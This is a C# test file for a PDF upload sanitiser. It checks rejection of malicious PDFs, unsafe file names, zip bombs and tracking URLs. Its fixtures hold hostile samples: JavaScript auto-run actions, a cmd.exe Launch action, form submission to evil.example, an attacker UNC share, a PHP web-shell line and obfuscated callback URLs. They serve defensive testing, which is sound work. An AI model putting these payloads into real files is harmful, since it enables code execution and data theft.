using System.Buffers.Binary;
using System.IO.Compression;
using System.Text;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using SecureImageUpload.Api;
using SecureImageUpload.Api.Services;
using SecureImageUpload.Api.Validation;
using FileFormat = SecureImageUpload.Api.Validation.FileFormat;

namespace SecureImageUpload.Tests;

public sealed class PdfUploadTests : IDisposable
{
    private static readonly Encoding Latin1 = Encoding.Latin1;
    private readonly string _root = Path.Combine(Path.GetTempPath(), "siu-pdf-tests-" + Guid.NewGuid().ToString("N"));

    public void Dispose()
    {
        if (Directory.Exists(_root)) Directory.Delete(_root, recursive: true);
    }

    // ---------- hand-written PDF fixtures ----------

    /// <summary>Classic cross-reference table file. Object N is objects[N-1]; object 1 must be the catalog.</summary>
    private static byte[] Build(IReadOnlyList<string> objects, string trailerExtra = "")
    {
        var file = new MemoryStream();
        void Write(string text) => file.Write(Latin1.GetBytes(text));

        Write("%PDF-1.7\n");
        var offsets = new List<long>();
        for (int i = 0; i < objects.Count; i++)
        {
            offsets.Add(file.Position);
            Write($"{i + 1} 0 obj\n{objects[i]}\nendobj\n");
        }

        long xref = file.Position;
        Write($"xref\n0 {objects.Count + 1}\n0000000000 65535 f \n");
        foreach (long offset in offsets) Write($"{offset:D10} 00000 n \n");
        Write($"trailer\n<< /Size {objects.Count + 1} /Root 1 0 R {trailerExtra} >>\nstartxref\n{xref}\n%%EOF\n");
        return file.ToArray();
    }

    /// <summary>One-page document: 1 catalog, 2 page tree (holds the inherited MediaBox), 3 page, 4 content, 5+ extras.</summary>
    private static byte[] Pdf(string catalogExtra = "", string pageExtra = "", string? content = null, string trailerExtra = "", params string[] extraObjects) =>
        Build(
        [
            $"<< /Type /Catalog /Pages 2 0 R {catalogExtra} >>",
            "<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 200 300] >>",
            $"<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Resources << >> {pageExtra} >>",
            content ?? Stream("", "BT ET"),
            .. extraObjects,
        ], trailerExtra);

    private static string Stream(string dictionaryEntries, byte[] body) =>
        $"<< {dictionaryEntries} /Length {body.Length} >>\nstream\n{Latin1.GetString(body)}\nendstream";

    private static string Stream(string dictionaryEntries, string body) => Stream(dictionaryEntries, Latin1.GetBytes(body));

    private static byte[] Flate(byte[] data)
    {
        using var compressed = new MemoryStream();
        using (var zlib = new ZLibStream(compressed, CompressionLevel.Optimal, leaveOpen: true)) zlib.Write(data);
        return compressed.ToArray();
    }

    private static string Hex(string text) => "<" + Convert.ToHexString(Latin1.GetBytes(text)) + ">";

    private static string LinkAnnotation(string action) =>
        $"<< /Type /Annot /Subtype /Link /Rect [0 0 50 50] /A {action} >>";

    /// <summary>Cross-reference stream file in which object 5 exists only inside the compressed object stream 6.</summary>
    private static byte[] PdfWithObjectStream(string hiddenObject)
    {
        var file = new MemoryStream();
        long[] offsets = new long[8];
        void Write(string text) => file.Write(Latin1.GetBytes(text));
        void Object(int number, string body)
        {
            offsets[number] = file.Position;
            Write($"{number} 0 obj\n{body}\nendobj\n");
        }

        Write("%PDF-1.7\n");
        Object(1, "<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>");
        Object(2, "<< /Type /Pages /Kids [3 0 R] /Count 1 /MediaBox [0 0 200 300] >>");
        Object(3, "<< /Type /Page /Parent 2 0 R /Contents 4 0 R /Resources << >> >>");
        Object(4, Stream("", "BT ET"));
        Object(6, Stream("/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", Flate(Latin1.GetBytes("5 0 " + hiddenObject))));

        offsets[7] = file.Position;
        byte[] entries = new byte[8 * 7]; // /W [1 4 2]
        void Entry(int number, byte type, uint field2, ushort field3)
        {
            entries[number * 7] = type;
            BinaryPrimitives.WriteUInt32BigEndian(entries.AsSpan(number * 7 + 1), field2);
            BinaryPrimitives.WriteUInt16BigEndian(entries.AsSpan(number * 7 + 5), field3);
        }
        Entry(0, 0, 0, 0xFFFF);
        foreach (int number in new[] { 1, 2, 3, 4, 6, 7 }) Entry(number, 1, (uint)offsets[number], 0);
        Entry(5, 2, 6, 0); // compressed: in object stream 6, index 0

        Write($"7 0 obj\n{Stream("/Type /XRef /Size 8 /W [1 4 2] /Root 1 0 R", entries)}\nendobj\nstartxref\n{offsets[7]}\n%%EOF\n");
        return file.ToArray();
    }

    // ---------- helpers ----------

    private PdfUploadService Service(Action<UploadOptions>? configure = null)
    {
        var options = new UploadOptions { StorageRoot = _root };
        configure?.Invoke(options);
        IOptions<UploadOptions> wrapped = Options.Create(options);
        return new PdfUploadService(wrapped, new PdfSanitizer(wrapped), new ImageStorage(wrapped), NullLogger<PdfUploadService>.Instance);
    }

    private Task<StoredDocument> Upload(byte[] data, string name = "doc.pdf", string contentType = "application/pdf", Action<UploadOptions>? configure = null) =>
        Service(configure).ProcessAsync("user-1", name, contentType, data, CancellationToken.None);

    private async Task AssertRejected(RejectReason expected, byte[] data, string name = "doc.pdf", string contentType = "application/pdf", Action<UploadOptions>? configure = null)
    {
        var ex = await Assert.ThrowsAsync<UploadRejectedException>(() => Upload(data, name, contentType, configure));
        Assert.True(expected == ex.Reason, $"expected {expected}, got {ex.Reason}: {ex.Message}");
        Assert.False(Directory.Exists(_root) && Directory.EnumerateFiles(_root, "*", SearchOption.AllDirectories).Any(), "nothing may be stored on rejection");
    }

    private string StoredText() => Latin1.GetString(File.ReadAllBytes(Directory.EnumerateFiles(_root, "*", SearchOption.AllDirectories).Single()));

    // ---------- accepted ----------

    [Fact]
    public async Task Valid_pdf_is_rebuilt_and_stored_under_random_name()
    {
        StoredDocument stored = await Upload(Pdf(content: Stream("", "BT /F1 12 Tf (Hello) Tj ET")), "statement.pdf");

        Assert.Equal(1, stored.Pages);
        string file = Directory.EnumerateFiles(_root, "*", SearchOption.AllDirectories).Single();
        Assert.Equal(stored.Id + ".pdf", Path.GetFileName(file));
        string text = StoredText();
        Assert.StartsWith("%PDF-", text);
        Assert.Contains("/MediaBox", text); // inherited from the page tree in the input
        Assert.Contains("(Hello) Tj", text);
    }

    [Fact]
    public async Task Page_limit_is_enforced()
    {
        byte[] twoPages = Build(
        [
            "<< /Type /Catalog /Pages 2 0 R >>",
            "<< /Type /Pages /Kids [3 0 R 4 0 R] /Count 2 /MediaBox [0 0 200 300] >>",
            "<< /Type /Page /Parent 2 0 R /Resources << >> >>",
            "<< /Type /Page /Parent 2 0 R /Resources << >> >>",
        ]);

        await AssertRejected(RejectReason.DimensionsExceeded, twoPages, configure: o => o.MaxPdfPages = 1);
        Assert.Equal(2, (await Upload(twoPages)).Pages);
    }

    [Fact]
    public async Task Metadata_and_private_page_data_are_stripped()
    {
        byte[] pdf = Pdf(
            catalogExtra: "/Metadata 5 0 R",
            pageExtra: "/PieceInfo << /App << /Private (SECRET-MARKER-2) >> >>",
            content: Stream("", "BT ET"),
            trailerExtra: "/Info 6 0 R",
            extraObjects:
            [
                Stream("/Type /Metadata /Subtype /XML", "<x:xmpmeta>SECRET-MARKER-1</x:xmpmeta>"),
                "<< /Title (SECRET-MARKER-3) /Author (Someone) >>",
            ]);

        await Upload(pdf);
        string stored = StoredText();
        Assert.DoesNotContain("SECRET-MARKER", stored);

        // The writer's own metadata (Info dictionary, XMP packet, product comment) must be gone as well.
        Assert.DoesNotContain("PDFsharp", stored);
        Assert.DoesNotContain("xmpmeta", stored);
        Assert.DoesNotContain("/Metadata", stored);
        Assert.DoesNotContain("/Producer", stored);
        Assert.DoesNotContain("/Info", stored);
    }

    // ---------- name / declared type / magic bytes ----------

    [Theory]
    [InlineData("doc.png")]
    [InlineData("doc.pdf.exe")]
    [InlineData("doc.pdf.txt")]
    [InlineData("doc.pdfx")]
    [InlineData("doc.docx")]
    public Task Non_pdf_extension_is_rejected(string name) => AssertRejected(RejectReason.UnsupportedType, Pdf(), name);

    [Theory]
    [InlineData("shell.php.pdf")]
    [InlineData("a.exe.pdf")]
    [InlineData("../a.pdf")]
    [InlineData("a.pdf.")]
    [InlineData("a.asp;.pdf")]
    [InlineData("a‮fdp.exe.pdf")]
    public Task Malicious_file_name_is_rejected(string name) => AssertRejected(RejectReason.BadFileName, Pdf(), name);

    [Theory]
    [InlineData("image/png")]
    [InlineData("application/octet-stream")]
    [InlineData("text/html")]
    public Task Wrong_content_type_is_rejected(string contentType) => AssertRejected(RejectReason.TypeMismatch, Pdf(), contentType: contentType);

    [Theory]
    [InlineData("\n")]
    [InlineData("GIF89a")]
    [InlineData("<html><script>alert(1)</script>")]
    [InlineData("MZ")]
    public Task Pdf_header_must_be_at_offset_zero(string prefix) =>
        AssertRejected(RejectReason.UnsupportedType, [.. Latin1.GetBytes(prefix), .. Pdf()]);

    [Fact]
    public async Task Formats_cannot_be_swapped_between_endpoints()
    {
        byte[] png = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0];
        await AssertRejected(RejectReason.UnsupportedType, png);

        IOptions<UploadOptions> options = Options.Create(new UploadOptions { StorageRoot = _root });
        var images = new ImageUploadService(options, new ImageSanitizer(options), new ImageStorage(options), NullLogger<ImageUploadService>.Instance);
        var ex = await Assert.ThrowsAsync<UploadRejectedException>(() => images.ProcessAsync("user-1", "doc.png", "image/png", Pdf(), CancellationToken.None));
        Assert.Equal(RejectReason.UnsupportedType, ex.Reason);
        ex = await Assert.ThrowsAsync<UploadRejectedException>(() => images.ProcessAsync("user-1", "doc.pdf", "application/pdf", Pdf(), CancellationToken.None));
        Assert.Equal(RejectReason.UnsupportedType, ex.Reason);
    }

    // ---------- structure ----------

    [Fact]
    public Task Pdf_with_appended_zip_is_rejected() =>
        AssertRejected(RejectReason.TrailingData, [.. Pdf(), .. Latin1.GetBytes("PK\u0003\u0004 zip payload")]);

    [Fact]
    public Task Encrypted_pdf_is_rejected() =>
        AssertRejected(RejectReason.Encrypted, Pdf(trailerExtra: "/Encrypt 5 0 R", extraObjects: "<< /Filter /Standard /V 1 /R 2 /O (x) /U (y) /P -44 >>"));

    [Fact]
    public Task Header_and_trailer_without_a_real_document_are_rejected() =>
        AssertRejected(RejectReason.DecodeFailed, Latin1.GetBytes("%PDF-1.7\nnot really a pdf\nstartxref\n9\n%%EOF\n"));

    [Fact]
    public Task Missing_eof_marker_is_rejected() =>
        AssertRejected(RejectReason.MalformedDocument, Pdf()[..^8]);

    [Fact]
    public Task Zip_bomb_in_object_stream_is_rejected_before_parsing()
    {
        string bomb = Stream("/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", Flate(new byte[32 * 1024 * 1024]));
        return AssertRejected(RejectReason.MalformedDocument, Pdf(extraObjects: bomb));
    }

    [Fact]
    public Task Object_stream_with_stacked_filters_is_rejected()
    {
        string stacked = Stream("/Type /ObjStm /N 1 /First 4 /Filter [/FlateDecode /FlateDecode]", Flate(Flate(new byte[64])));
        return AssertRejected(RejectReason.MalformedDocument, Pdf(extraObjects: stacked));
    }

    [Fact]
    public Task Zip_bomb_in_page_content_is_rejected() =>
        AssertRejected(RejectReason.MalformedDocument, Pdf(content: Stream("/Filter /FlateDecode", Flate(new byte[8 * 1024 * 1024]))),
            configure: o => o.PdfMaxInflatedMegabytes = 1);

    // ---------- active content ----------

    public static TheoryData<string, string, string> ActiveContent => new()
    {
        { "/OpenAction 5 0 R", "", "<< /S /JavaScript /JS (app.alert\\(1\\)) >>" },
        { "/OpenAction 5 0 R", "", "<< /S /#4AavaScript /#4A#53 (app.alert\\(1\\)) >>" },
        { "/Names << /JavaScript << /Names [(x) 5 0 R] >> >>", "", "<< /S /JavaScript /JS 5 0 R >>" },
        { "", "/AA << /O 5 0 R >>", "<< /S /JavaScript /JS (this.print\\(\\)) >>" },
        { "", "/Annots [5 0 R]", LinkAnnotation("<< /S /Launch /F (cmd.exe) >>") },
        { "", "/Annots [5 0 R]", LinkAnnotation("<< /S /GoToR /F (\\\\\\\\attacker\\\\share\\\\x.pdf) /D [0 /Fit] >>") },
        { "", "/Annots [5 0 R]", LinkAnnotation("<< /S /SubmitForm /F << /FS /URL /F (http://evil.example/x) >> >>") },
        { "", "/Annots [5 0 R]", "<< /Type /Annot /Subtype /FileAttachment /Rect [0 0 9 9] /FS 6 0 R >>" },
        { "/Names << /EmbeddedFiles << /Names [(a.exe) 5 0 R] >> >>", "", "<< /Type /Filespec /F (a.exe) >>" },
        { "/AcroForm << /Fields [] /XFA 5 0 R >>", "", "<< /Length 0 >>\nstream\n\nendstream" },
        { "", "/Annots [5 0 R]", "<< /Type /Annot /Subtype /RichMedia /Rect [0 0 9 9] >>" },
    };

    [Theory]
    [MemberData(nameof(ActiveContent))]
    public async Task Active_content_is_rejected_by_default_and_removed_when_tolerated(string catalogExtra, string pageExtra, string fifthObject)
    {
        byte[] pdf = Pdf(catalogExtra, pageExtra, Stream("", "BT ET"), "", fifthObject, "<< /Type /Filespec /F (x) >>");

        await AssertRejected(RejectReason.ActiveContent, pdf);

        await Upload(pdf, configure: o => o.PdfRejectActiveContent = false);
        string stored = StoredText();
        foreach (string gone in new[] { "JavaScript", "/JS", "/Launch", "/GoToR", "/SubmitForm", "/Annots", "/AA", "/OpenAction", "/AcroForm", "/XFA", "Filespec", "RichMedia", "app.alert", "cmd.exe", "attacker" })
            Assert.DoesNotContain(gone, stored);
    }

    [Fact]
    public Task Javascript_hidden_in_a_compressed_object_stream_is_rejected() =>
        AssertRejected(RejectReason.ActiveContent, PdfWithObjectStream("<< /S /JavaScript /JS (app.alert\\(1\\)) >>"));

    [Fact]
    public async Task Document_using_object_streams_is_accepted_when_clean()
    {
        StoredDocument stored = await Upload(PdfWithObjectStream("[0 /Fit]"));
        Assert.Equal(1, stored.Pages);
        Assert.DoesNotContain("/OpenAction", StoredText());
    }

    [Fact]
    public Task Php_payload_inside_a_compressed_stream_is_rejected() =>
        AssertRejected(RejectReason.ActiveContent,
            Pdf(content: Stream("/Filter /FlateDecode", Flate(Latin1.GetBytes("BT ET\n% <?php system($_GET[0]); ?>")))));

    // ---------- canary tokens / external references ----------

    [Fact]
    public async Task Ordinary_link_is_removed_and_follows_url_policy()
    {
        byte[] pdf = Pdf(pageExtra: "/Annots [5 0 R]", content: Stream("", "BT ET"),
            extraObjects: LinkAnnotation("<< /S /URI /URI (https://unknown-site.example.org/page) >>"));

        await AssertRejected(RejectReason.ExternalUrl, pdf, configure: o => o.RejectExternalUrls = true);

        await Upload(pdf);
        Assert.DoesNotContain("example.org", StoredText());
        Assert.DoesNotContain("/Annots", StoredText());
    }

    [Fact]
    public Task Canary_url_in_a_link_is_rejected() =>
        AssertRejected(RejectReason.CanaryToken, Pdf(pageExtra: "/Annots [5 0 R]", content: Stream("", "BT ET"),
            extraObjects: LinkAnnotation("<< /S /URI /URI (http://abc123.canarytokens.com/x) >>")));

    [Fact]
    public Task Canary_url_written_as_a_hex_string_is_rejected() =>
        AssertRejected(RejectReason.CanaryToken, Pdf(pageExtra: "/Annots [5 0 R]", content: Stream("", "BT ET"),
            extraObjects: LinkAnnotation($"<< /S /URI /URI {Hex("http://abc123.canarytokens.com/x")} >>")));

    [Fact]
    public Task Canary_url_written_as_utf16_is_rejected()
    {
        string utf16 = "<FEFF" + Convert.ToHexString(Encoding.BigEndianUnicode.GetBytes("http://x.oastify.com/a")) + ">";
        return AssertRejected(RejectReason.CanaryToken, Pdf(catalogExtra: $"/URI << /Base {utf16} >>"));
    }

    [Fact]
    public Task Canary_url_inside_a_compressed_stream_is_rejected() =>
        AssertRejected(RejectReason.CanaryToken,
            Pdf(content: Stream("/Filter /FlateDecode", Flate(Latin1.GetBytes("BT (http://abc.interact.sh/t) Tj ET")))));

    [Fact]
    public Task Canary_url_hidden_in_an_object_stream_is_rejected() =>
        AssertRejected(RejectReason.CanaryToken, PdfWithObjectStream("<< /S /URI /URI (http://t.canarytokens.net/a) >>"));

    // ---------- storage isolation ----------

    [Fact]
    public async Task Stored_pdf_is_only_served_to_its_owner_and_only_as_a_document()
    {
        IOptions<UploadOptions> options = Options.Create(new UploadOptions { StorageRoot = _root });
        var storage = new ImageStorage(options);
        var service = new PdfUploadService(options, new PdfSanitizer(options), storage, NullLogger<PdfUploadService>.Instance);

        StoredDocument stored = await service.ProcessAsync("alice", "a.pdf", "application/pdf", Pdf(), CancellationToken.None);

        var own = storage.TryOpen("alice", stored.Id, FileFormat.Pdf);
        Assert.NotNull(own);
        own.Value.Stream.Dispose();
        Assert.Null(storage.TryOpen("bob", stored.Id, FileFormat.Pdf));
        Assert.Null(storage.TryOpen("alice", stored.Id, FileFormat.Png, FileFormat.Jpeg));
    }
}
